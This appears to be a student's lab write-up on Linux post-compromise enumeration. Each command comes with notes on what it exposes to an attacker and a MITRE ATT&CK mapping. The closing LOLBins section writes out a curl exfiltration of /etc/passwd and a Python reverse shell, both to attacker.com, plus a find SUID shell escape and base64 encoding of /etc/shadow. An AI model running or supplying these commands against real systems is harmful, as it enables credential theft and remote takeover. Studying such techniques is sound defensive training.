# Baseline Enumeration


## Script

<img width="1509" height="812" alt="image" src="https://github.com/user-attachments/assets/8252971d-dda1-4632-9d7f-b725691dc515" />

<img width="1474" height="812" alt="image" src="https://github.com/user-attachments/assets/44e752c5-7c95-44cd-84f0-7c7f5c798d3d" />

<img width="1459" height="812" alt="image" src="https://github.com/user-attachments/assets/e1d6da5b-5028-4d46-b8b9-6f45d7404279" />

<img width="1481" height="776" alt="image" src="https://github.com/user-attachments/assets/b40624bd-e28f-4595-9ba9-ad2f02989023" />


## 1. Current users, groups, and privleges

command: `id`

<img width="1259" height="70" alt="image" src="https://github.com/user-attachments/assets/fbf2000d-0be9-4348-8f70-713cae873132" />


What it does: Prints the current user's UID, primary GID, and all the supplementary group memberships in numeric and name form.

It reveals whether the account has sudo, wheel or docker group permissions which determines privledge escalation paths available without any exploijt.

[MITRE T1033 - System Owner/User Dsicovery](https://attack.mitre.org/techniques/T1033/)

## 2. Running processes

command: `ps aux`

<img width="1030" height="686" alt="image" src="https://github.com/user-attachments/assets/ab5515f1-f816-4105-8cd6-feadfc0e23fe" />

What it does: Lists every running processes on the system with owner, PID, CPI/memory usage, and the full command line arguments used to start it.

It reveals credentials passed on the command line, custom application paths, monitorng/EDR agents, and service account names that can be targeted for lateral movement.

[MITRE: T1057 - Process Discovery](https://attack.mitre.org/techniques/T1057/)

## 3. Open network sockets and connections

Command: `ss -tilpn`

<img width="1246" height="137" alt="image" src="https://github.com/user-attachments/assets/0baaabe7-d318-40ec-9d91-e87fc5a2c2b5" />


What it does: Lists all listening and established TCP or UDP sockets with their local or remote address:port and the owning process name.

It teveals which services accept network connections, wheter ports aare exposed to the network or only localhost and any active outbound connections thaty may indicate C2 activity.

[MITRE: T1049 - System Network Connections Discovery](https://attack.mitre.org/techniques/T1049/)

## 4. Running services

command: `systemctl list-units --type=sservice --state=running`

<img width="960" height="473" alt="image" src="https://github.com/user-attachments/assets/8faade1b-f696-4b09-b3a6-b88be8e0164c" />


What it does: Lists evert systemd service unit that is currently active and running

This reveals the full software stack running on the host, like web servers, databases, backup agents, and monitoring tools. Each of these has a potential attack surface

[MITRE: T1007 - System Service Discovery](https://safeguard.sh/resources/blog/mitre-attack-t1007-system-service-discovery)



## 5. All Local users 

Command: `cat /etc/passwd`

<img width="522" height="331" alt="image" src="https://github.com/user-attachments/assets/73b59f43-e8f4-4f41-b38d-7d889624f893" />

What it reveals: The output reveals to the attacker records per account, so accounts with UID 0 beyond root are red flags. There are also accounts whose shell field is `/bin/bash` or `/bin/sh` which are interactive, but accounts that are `/sbin/nologin` or `/bin/false` are service accounts that can not be directory logged into. The Home Directory paths can tell attackers where sensitive data is stored, such as SSH keys, configurations, and history files.

[MITRE ATT&CK: T1087.001](https://attack.mitre.org/techniques/T1087/)



## 6. All Local groups

Command `cat /etc/group` 

<img width="532" height="556" alt="image" src="https://github.com/user-attachments/assets/765693d6-3eee-48c3-9639-9cee99bc5d40" />


What it reveals: `/etc/group` maps the group names to GIDs and their member usernames. An attacker is able to cross reference all the information with `/etc/passwd` in order to build a better picture of all account privileges.

MITRE ATT&CK: T1069.001 Permission Groups Discovery: Local Groups


## 7. Users in sudo Group

Command:
```
grep -E "^sudo|^wheel|^admin" /etc/group
getent group sudo
```

<img width="467" height="147" alt="image" src="https://github.com/user-attachments/assets/e197791c-4966-48d1-93e6-e604786e6e9c" />


What this reveals: This reveals every account that has the potential to reach root via sudo. An attacker can target these account specifically for credential stuffing attacks, and compromising any of them can give full access to the system. 

MITRE ATT&CK: T1068.001 Permission Groups Discovery: Local groups


## 8. Network configuration

Command: `ip addr show; ip route show; cat /etc/resolv.conf; cat /etc/hosts`

<img width="895" height="343" alt="image" src="https://github.com/user-attachments/assets/05f78e1f-850c-4195-9337-8d998f26f213" />


What this reveals: This output reveals all interface and their IP addresses. This also includes secondary IPs that could reach isolated network segments. It also exposes the routing table. `etf/resolv.conf` exposes the internal DNS  servers, which can be targetable and reveal the internal domain name. This also reveals hostnames that do not appear in public DNS.

MITRE ATT&CK: T1016 (System Network Configuration Discovery)

## 9. Firewall Policies

Command:


What this reveaks: Firewall rules tells an attacker what traffic is allowed or blocked. An empty INPUT chain means no host based firewall is enforced and all ports are reachable. Ruleths at allow inbound traffic only from a specific management IP reveal the management infrastructure. Outbound rules, or lack thereof, confirm wether a reverse-shell C2 callback will be blocked. 

MITRE ATT&CK: T1518.001 - Software Discovery: Security Software discovery

## 10. ARP Table

Command: `arp -n`


<img width="797" height="146" alt="image" src="https://github.com/user-attachments/assets/d0acf14d-bbd1-4d99-a8c0-953cdc7c2ca2" />


What it reveals: The ARP cache lists any recently communicated hosts, such as IP addresses, MAC addresses, and interface. This would be able to give attackers a decent map of live hosts withing sending any packets, as the cache was already populated by normal traffic.


## 11. SMB Sessions

Command:

```
smbstatus
ps aux | grep -iE "smb|nmb|winbind"
ss -tnp | grep -E ":139|:445"
```

Screenshot:


What this reveals: `smbstatus` , if Samba is running, shows active SMB sessions including the remote client IP, username, which shares are currently open. This directly exposes credential usage patterns, which users access which shares. Ports 139/445 in the `ss` output confirms whether an SMB service is listening. In the case that it is, the host may be exploitable via EternalBlue or misconfiugred shares. An active session to another host reveals credentials that could be reuseable. 

[MITE ATT&CK: T1049L System Network Connections Discovery and T1021.002 Remote Services: SMB/Windows Admin Shares](https://attack.mitre.org/techniques/T1021/002/) 

## 12. System Information

Command: ` uname -a; hostnamectl; cat /etc/os-release; lscpu; free -h`

Screenshot; 

What this reveals: `uname -a` provides the kernel version and build date, which attackers are able to cross references the build against any known and documented vulnerabilities to find any local privilege escalation exploits. `hostnamectl` and `/etc/os-release` reveal the exact distribution, version and variant and can narrow down known exploits. `lscpu` shows the architecture to select shellcode that fits. `free -h` shows available memory which can give the attacker more information about how large any payloads should be.

[MITRE ATT&CK: T1082: System Information Discovery] (https://attack.mitre.org/techniques/T1082/)

# Task 1  Threat Actor Tradecraft (Commands 13-32)

## 13. Sudo Privileges / NOPASSWD Entires

Command:

```
sudo -l 
cat /etc/sudoers 2>/dev/null
cat /etc/sudoers.d/* 2>/dev/null
```

<img width="1038" height="390" alt="image" src="https://github.com/user-attachments/assets/c6a6628a-6d87-4fb5-a875-8a5d4d624f3f" />


What this reveals: `sudo l` lists which commands the current user can run as root. the NOPASSWSD  entires are exploitable without knowint the root password.

[MITRE ATT*CK: 51548.003 Sudo & Sudo caching](https://attack.mitre.org/techniques/T1548/003/)


## 14. Logged in Users / Sessions / Login History

Command: `who; w; last -n 20; sudo last -n 20`

<img width="1072" height="189" alt="image" src="https://github.com/user-attachments/assets/a61f54cd-eb90-43b3-84dd-82ca388d22db" />

What it reveals: This reveals who is watching right now, and who has been here before. Active sessions reveal if an admin is logged in, which could be dangerous for an attacker. Login history reveals patterns, as to which ones are regularly used, at what time, etc. Source IPs in login recoreds map out wjere admins connect from. giving pivot targets outside the current machine.

[MITRE ATT&CK: T1033 System Owner/User Discovery](https://attack.mitre.org/techniques/T1033/)

## 15: Environment Variables

Command: 
```
env
prinvenv
cat /proc/1/environ 2>/dev/null | tr '\0' '\n`
```

<img width="965" height="533" alt="image" src="https://github.com/user-attachments/assets/bf8edd05-43a5-4d85-a788-ed45ca8f3a73" />


<img width="1493" height="816" alt="image" src="https://github.com/user-attachments/assets/9a305450-1a83-4378-a427-01be0c79414c" />

What this reveals:" Environment variables are runtime configuration processes that inherit without storing in a file. They frequently carry credentials, API keys, database connection and internal hostname that developers put there try avoid hardcoding secrets. Any variable referencing a password, token, key, anything of the sort is a direct credential finding. 

[MITRE ATT&CK: T1552.007 Unsecured Container API](https://attack.mitre.org/techniques/T1552/007/)


## 16 Home Directory Listing

Command:

```
ls -la /home/
ls -la ~/
```

<img width="808" height="851" alt="image" src="https://github.com/user-attachments/assets/60c65aed-862f-4f6a-b57e-d09327c89a83" />

Purpose: List all home directories on the system and inspect the current user's home directory contents, including hidden files.

What the Output Reveals to an Attacker:
Home directories are where users store their most sensitive operational data: SSH keys, shell history, browser profiles, application credentials, and configuration files. Access to any home directory, even read-only, is a high-value reconnaissance opportunity. .ssh/ contains keys that may grant access to other systems. Configuration dotfiles reveal what services a user authenticates to and sometimes embed credentials directly. Backup or archive files left in home directories often contain older copies of things the user considered sensitive enough to keep.

[MITRE ATT&CK: T1083 — File and Directory Discovery](https://attack.mitre.org/techniques/T1083/)

## 17 Password Shadow File

Command:

```
cat /etc/shadow 2>/dev/null
```

<img width="511" height="135" alt="image" src="https://github.com/user-attachments/assets/8c5aa9c8-cf77-4cea-b51a-f2851238bcd1" />

Access was denied in this screenshot.

Purpose: Attempt to read /etc/shadow, which stores hashed passwords for local accounts. Readable only by root under normal conditions.

What the Output Reveals to an Attacker:
/etc/shadow stores the hashed passwords for every local account on the system. Readable access is a critical finding — it means offline password cracking is possible against every account simultaneously. Modern hashes are resistant to brute-force for strong passwords, but weak or reused passwords fall quickly. Even inaccessible shadow file permissions confirm how many local accounts exist and which are active, supplementing earlier user enumeration.

[MITRE ATT&CK: T1003.008 — OS Credential Dumping: /etc/passwd and /etc/shadow](https://attack.mitre.org/techniques/T1003/008/)

## 18 Kernel and OS Version

Command:

```
uname -a
cat /etc/os-release
```

<img width="1212" height="354" alt="image" src="https://github.com/user-attachments/assets/222ef574-54f0-43dc-9e29-bbc2c28d1506" />


Purpose: Identify the exact kernel version and Linux distribution, used to match against known privilege escalation exploits.

What the Output Reveals to an Attacker:

The kernel version determines which local privilege escalation (LPE) exploits apply. Unpatched kernels are one of the most reliable escalation paths — public exploits are widely available for many CVEs, and the window between kernel release and patch deployment on production systems is often months or years. The OS version also signals what security features are active: older distributions may lack AppArmor, SELinux, or seccomp profiles that would otherwise contain a compromised process.

[MITRE ATT&CK: T1082 — System Information Discovery](https://attack.mitre.org/techniques/T1082/)

## 19 Mounted Filesystems

Command:
```
mount | column -t
cat /etc/fstab
```

<img width="1543" height="706" alt="image" src="https://github.com/user-attachments/assets/0f0dde8e-52dc-4cfc-8adf-2dedee089d7a" />


<img width="1270" height="402" alt="image" src="https://github.com/user-attachments/assets/0d1b9e46-c0ab-434e-9b98-9d6b4d318750" />


Purpose: List all currently mounted filesystems and persistent mount configurations, including network shares and removable media.

What the Output Reveals to an Attacker:

Mounted filesystems reveal what storage is accessible and under what permissions. NFS mounts are especially significant: network-mounted shares that are no_root_squash allow a local root user to act as root on the share , a cross-host privilege escalation. Writable NFS mounts accessible from another system make it possible to plant SUID binaries that escalate on the mounting host. Filesystem flags like noexec and nosuid tell an attacker which mounts can be used for payload staging.

[MITRE ATT&CK: T1082 — System Information Discovery](https://attack.mitre.org/techniques/T1082/)

## 20 Active Network Connections

Command:

```
ss -tulnp 2>/dev/null
netstat -tulnp 2>/dev/null
```

<img width="1511" height="606" alt="image" src="https://github.com/user-attachments/assets/ba3d3d96-859a-4a4b-a952-eda2430425a9" />




Purpose: List all listening and established TCP/UDP connections with the owning process, revealing internal services not visible from outside.

What the Output Reveals to an Attacker:

Active network connections are a live picture of the host's communication patterns. Listening services on loopback addresses are only reachable from the local machine — they represent internal attack surface that is invisible from outside but accessible post-compromise. Established connections identify what systems this host is actively talking to, which are the most likely lateral movement targets. The process column maps connections to owning services, confirming which applications are running and potentially vulnerable.

[MITRE ATT&CK: T1049 — System Network Connections Discovery](https://attack.mitre.org/techniques/T1049/)

## R1 : Linux Capabilities

Command:

```
getcap -r / 2>/dev/null
```

<img width="1254" height="126" alt="image" src="https://github.com/user-attachments/assets/1666f57c-d77f-4689-ad1d-9f7e9cc7873f" />


Purpose: Recursively search the entire filesystem for binaries with assigned Linux capabilities, fine-grained privileges that grant specific root powers without full SUID.

What the Output Reveals to an Attacker:

Linux capabilities are a fine-grained alternative to SUID — they grant a process one specific root power without full root access. From an attacker's perspective they are equally exploitable: a binary with cap_setuid can change the process UID to 0; cap_net_raw allows packet capture; cap_dac_override bypasses all file permission checks. Many capabilities are as powerful as root for specific attack goals, and they are frequently overlooked by defenders because they don't show up in SUID searches.

MITRE ATT&CK: T1548 — Abuse Elevation Control Mechanism

## R2 — Configuration File Hunting

Command:

```
find /etc /var /opt /home 2>/dev/null -name "*.conf" -o -name "*.config" -o -name "*.cfg" -o -name "*.ini" | head -40
```

<img width="1456" height="841" alt="image" src="https://github.com/user-attachments/assets/71ddfe52-9360-4903-b33c-f03299542916" />


Purpose: Search common directories for configuration files that may contain credentials, connection strings, or internal service details.

What the Output Reveals to an Attacker:

Configuration files are where services store their operational secrets. Database connection strings, API keys, encryption key paths, internal service URLs, and authentication credentials are all commonly found in plaintext config files. Even a config file that contains no credentials itself reveals the service's architecture — what it connects to, how it authenticates, and where its data lives. Credentials found in config files are frequently reused across other services and systems.

[MITRE ATT&CK: T1552.001 — Unsecured Credentials: Credentials in Files](https://attack.mitre.org/techniques/T1552/001/)

## Recently Modified Files

Command:

```
find / -mmin -60 2>/dev/null | grep -v "^/proc" | grep -v "^/sys"
```

<img width="1469" height="520" alt="image" src="https://github.com/user-attachments/assets/b4a67809-1ac4-4409-9448-f071cd69b932" />


Purpose: Find files modified in the last 60 minutes, revealing active system activity and recently changed configurations.

What the Output Reveals to an Attacker:

Recently modified files provide temporal context — they show what changed on the system just before access was gained. This is valuable both offensively and forensically: an attacker uses it to find files that are actively being written to (logs, caches, session data) or recently configured (new credentials, new services). It also reveals what the legitimate user was working on, which often points directly to the most sensitive material on the system.

[MITRE ATT&CK: T1083 — File and Directory Discovery](https://attack.mitre.org/techniques/T1083/)

## Strings in Binaries

Command:

```
strings /usr/bin/* 2>/dev/null | grep -iE "password|passwd|secret|key|token|credential" | head -30
```

<img width="1286" height="633" alt="image" src="https://github.com/user-attachments/assets/fbaf2821-bb4e-4fa4-b615-4eb1886b56d7" />


Purpose: Extract readable strings from compiled binaries and filter for credential-related keywords hardcoded at compile time.

What the Output Reveals to an Attacker:

strings extracts human-readable text from binary files, revealing hardcoded values the developer never intended to expose. Credentials embedded at compile time, internal hostnames, API endpoints, and version strings all appear in binary output. This is especially useful against compiled web application backends, custom daemons, and scripts that have been base64-encoded or obfuscated — the underlying strings usually survive the encoding and appear in the extracted output.

[MITRE ATT&CK: T1552.001 — Unsecured Credentials: Credentials in Files](https://attack.mitre.org/techniques/T1552/001/)

R5 — NetworkManager Saved Credentials

Command:

```
cat /etc/NetworkManager/system-connections/* 2>/dev/null
```

<img width="986" height="196" alt="image" src="https://github.com/user-attachments/assets/e163f6fc-d1cb-4480-9e2e-825e72cc2ca4" />

Output here revealed NetworkManager stored no credentials on the host, with the redirect showing 1- meaning its empty.

Purpose: Read NetworkManager connection profiles, which store Wi-Fi passphrases, VPN credentials, and static network configurations in plaintext.

What the Output Reveals to an Attacker:

NetworkManager stores connection profiles that often include previously used Wi-Fi passphrases, VPN credentials, and static IP configurations for internal networks. These credentials are stored on disk in a readable format and persist long after the connection was last used. A passphrase found here may still be valid, and it reveals the name of the network the machine has connected to — useful for social engineering or identifying the target's physical location and network environment.

[MITRE ATT&CK: T1552.001 — Unsecured Credentials: Credentials in Files](https://attack.mitre.org/techniques/T1552/001/)


Login History

Command:

```
last -n 20 2>/dev/null
```

<img width="235" height="45" alt="image" src="https://github.com/user-attachments/assets/47c930de-d2bf-44c1-97e6-6f2748d47994" />


No output here, as there is no entries logged.


Purpose: Display the 20 most recent successful login events, including source IP addresses, timestamps, and session durations.

What the Output Reveals to an Attacker:

Login history reveals access patterns — the typical hours, source IPs, and frequency of legitimate logins. An attacker uses this to blend in: logging in during normal business hours from an IP that resembles prior entries reduces the chance of alerting a defender. Unusual entries — logins from new IPs, at odd hours, or with very short session durations — may indicate the system has already been accessed by someone else.

MITRE ATT&CK: T1033 — System Owner/User Discovery

R8 — Running Processes

Command:

```
ps aux --sort=-%cpu | head -30
```

<img width="1564" height="829" alt="image" src="https://github.com/user-attachments/assets/b319eacf-1ae1-4382-9e4c-186b279cfcd4" />


Purpose: List all running processes with their owning user, CPU usage, and full command line, sorted by resource consumption.

What the Output Reveals to an Attacker:

The process list is a snapshot of everything the system is doing. Processes running as root that the attacker can interact with are privilege escalation targets. Web servers, database daemons, and custom application processes reveal the software stack and version fingerprints. Any process running from an unusual path — /tmp, /dev/shm, a user home directory — is a strong indicator of prior compromise or a misconfigured service.

MITRE ATT&CK: T1057 — Process Discovery

R9 — Installed Packages

Command:

```
dpkg -l 2>/dev/null | grep -iE "web|sql|ftp|ssh|net|hack|exploit"
```
<img width="1556" height="776" alt="image" src="https://github.com/user-attachments/assets/122734de-b4df-475a-aacb-a4f04bcff499" />


Purpose: Filter the installed package list for security-relevant software — web servers, databases, network tools, and penetration testing utilities.

What the Output Reveals to an Attacker:
Installed packages define the attack surface at the application layer. A database package confirms there is a database to target. An FTP or Telnet package signals unencrypted credential transmission. Penetration testing tools already installed (nmap, metasploit, john) mean the attacker has a ready-made toolkit without needing to transfer anything — reducing detection risk significantly.

MITRE ATT&CK: T1518 — Software Discovery

R10 — Writable Files Owned by Root

Command:

```
find / -user root -writable 2>/dev/null | grep -v "^/proc" | grep -v "^/sys"
```
<img width="1057" height="835" alt="image" src="https://github.com/user-attachments/assets/6534cab5-5523-4377-a1f5-d3d5a9b3bc4d" />



Purpose: Find files owned by root that the current user has write access to — potential privilege escalation paths.

What the Output Reveals to an Attacker:

A root-owned writable file is a privilege escalation opportunity waiting for a trigger. If that file is a script called by a cron job, a service config, or a binary executed with elevated privileges, writing to it converts current user access into root. Even files not directly in an execution path are valuable — replacing a root-owned config can redirect a service to load attacker-controlled content the next time it restarts.

MITRE ATT&CK: T1548 — Abuse Elevation Control Mechanism

R11 — SSH Keys & Config

Command:

```
find / -name "id_rsa" -o -name "id_ed25519" -o -name "authorized_keys" 2>/dev/null
cat ~/.ssh/config 2>/dev/null
```

<img width="775" height="111" alt="image" src="https://github.com/user-attachments/assets/980ddbfd-3db6-45ea-9b0b-90364629e139" />


No SSH private keys or authorized keys files were found

Purpose: Locate private SSH keys and SSH client configs that may grant passwordless access to other systems on the network.

What the Output Reveals to an Attacker:

A private key found on a compromised host is an immediate lateral movement opportunity. SSH configs map shorthand hostnames to real IPs, usernames, and key files — essentially a pre-built pivot map the legitimate user created for their own convenience. authorized_keys files reveal which public keys are trusted on this host, and finding the matching private key anywhere on the network completes that access path.

MITRE ATT&CK: T1552.004 — Unsecured Credentials: Private Keys

R12 — Bash History

Command:

```
cat ~/.bash_history 2>/dev/null
cat /root/.bash_history 2>/dev/null
```

<img width="760" height="540" alt="image" src="https://github.com/user-attachments/assets/d80547c1-610c-4cf9-ae6e-5554a38ae9a9" />


Purpose: Read command history files, which often contain credentials typed directly into the terminal, previous connection commands, and sensitive file paths.

What the Output Reveals to an Attacker:

Shell history is an unintentional credential store. Passwords passed as command-line arguments (mysql -u root -pSecret123), curl commands with API tokens, scp commands revealing other hosts and usernames, and sudo commands showing what the user has escalated to before — all of this persists in plaintext in the history file. It is one of the highest-yield single files on a Linux system for an attacker who has just gained access.

MITRE ATT&CK: T1552.003 — Unsecured Credentials: Bash History


# LOLBins

## curl - Data exfiltration

`curl -X POST -d @/etc/passwd http://attacker.com/collect`

Purpose: This transfers files off a target system used by developers and system administrators everyday. Defenders rarely alert it. An attacker can use it to exfiltrate 

## `python3` = Reverse Shell

`python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("attacker.com",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh"])'`

Purpose: Spawns a fully interactive reverse shell using Python, which is installed by default on every Linux system.

## `find` = SUID Privilege Escalation

` find . -exec /bin/sh -p; quit`

Purpose: Abuses the -exec flag of find to spawn a shell, eplouting the fact that find is commonly granted SUID or sudo permissions

## `base64` - Payload Obfuscation

`base64 /etc/shadow > /tmp.shadow.b64`

`base64 -d shadow.b64`

Purpose: This encodes sensititve file contents or malicious payloads in Base64, it bypasses and log monitoring that looks for known string.

## `awk -F '$3  == 0 {print $1)' /etc/passwd`

Purpose: This uses awwk to parse structed files and etract high valud data, with this case, all accounts with UID 0.


# Compression

Used tar to compress

<img width="826" height="75" alt="image" src="https://github.com/user-attachments/assets/93fe4e8e-2c83-4814-ab07-a4c6eecf17af" />


also with zip:

<img width="1119" height="721" alt="image" src="https://github.com/user-attachments/assets/5ae9f27d-3c58-477f-9669-bc403d064151" />


